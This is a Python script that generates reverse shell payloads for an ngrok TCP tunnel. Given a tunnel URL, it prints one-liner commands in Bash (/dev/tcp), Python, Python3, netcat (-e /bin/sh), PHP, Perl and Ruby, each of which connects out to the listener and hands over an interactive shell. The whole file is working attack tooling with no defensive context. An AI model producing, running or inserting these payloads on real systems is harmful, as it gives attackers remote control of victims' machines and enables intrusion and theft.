#!/usr/bin/env python3
"""
Payload Generator for Ngrok Reverse Shell
This script provides methods to generate reverse shell payloads in various formats
"""

import sys
from urllib.parse import urlparse


def generate_bash_payload(hostname, port):
    """Generate a bash reverse shell payload"""
    return f"bash -i >& /dev/tcp/{hostname}/{port} 0>&1"


def generate_python_payload(hostname, port):
    """Generate a Python reverse shell payload"""
    return f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{hostname}\",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"


def generate_python3_payload(hostname, port):
    """Generate a Python3 reverse shell payload"""
    return f"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{hostname}\",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"


def generate_nc_payload(hostname, port):
    """Generate a netcat reverse shell payload"""
    return f"nc -e /bin/sh {hostname} {port}"


def generate_php_payload(hostname, port):
    """Generate a PHP reverse shell payload"""
    return f"php -r '$sock=fsockopen(\"{hostname}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"


def generate_perl_payload(hostname, port):
    """Generate a Perl reverse shell payload"""
    return f"perl -e 'use Socket;$i=\"{hostname}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'"


def generate_ruby_payload(hostname, port):
    """Generate a Ruby reverse shell payload"""
    return f"ruby -rsocket -e'f=TCPSocket.open(\"{hostname}\",{port}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'"


def generate_all_payloads(ngrok_url):
    """Generate all available payload formats"""
    parsed = urlparse(ngrok_url)
    hostname = parsed.hostname
    port = parsed.port
    
    print(f"Ngrok Tunnel: {ngrok_url}")
    print("\nAvailable Payloads:\n")
    
    print("Bash:")
    print(generate_bash_payload(hostname, port))
    print()
    
    print("Python:")
    print(generate_python_payload(hostname, port))
    print()
    
    print("Python3:")
    print(generate_python3_payload(hostname, port))
    print()
    
    print("Netcat:")
    print(generate_nc_payload(hostname, port))
    print()
    
    print("PHP:")
    print(generate_php_payload(hostname, port))
    print()
    
    print("Perl:")
    print(generate_perl_payload(hostname, port))
    print()
    
    print("Ruby:")
    print(generate_ruby_payload(hostname, port))


def main():
    if len(sys.argv) != 2:
        print("Usage: python payload_generator.py <ngrok_tunnel_url>")
        print("Example: python payload_generator.py tcp://0.tcp.ngrok.io:12345")
        sys.exit(1)
    
    ngrok_url = sys.argv[1]
    generate_all_payloads(ngrok_url)


if __name__ == "__main__":
    main()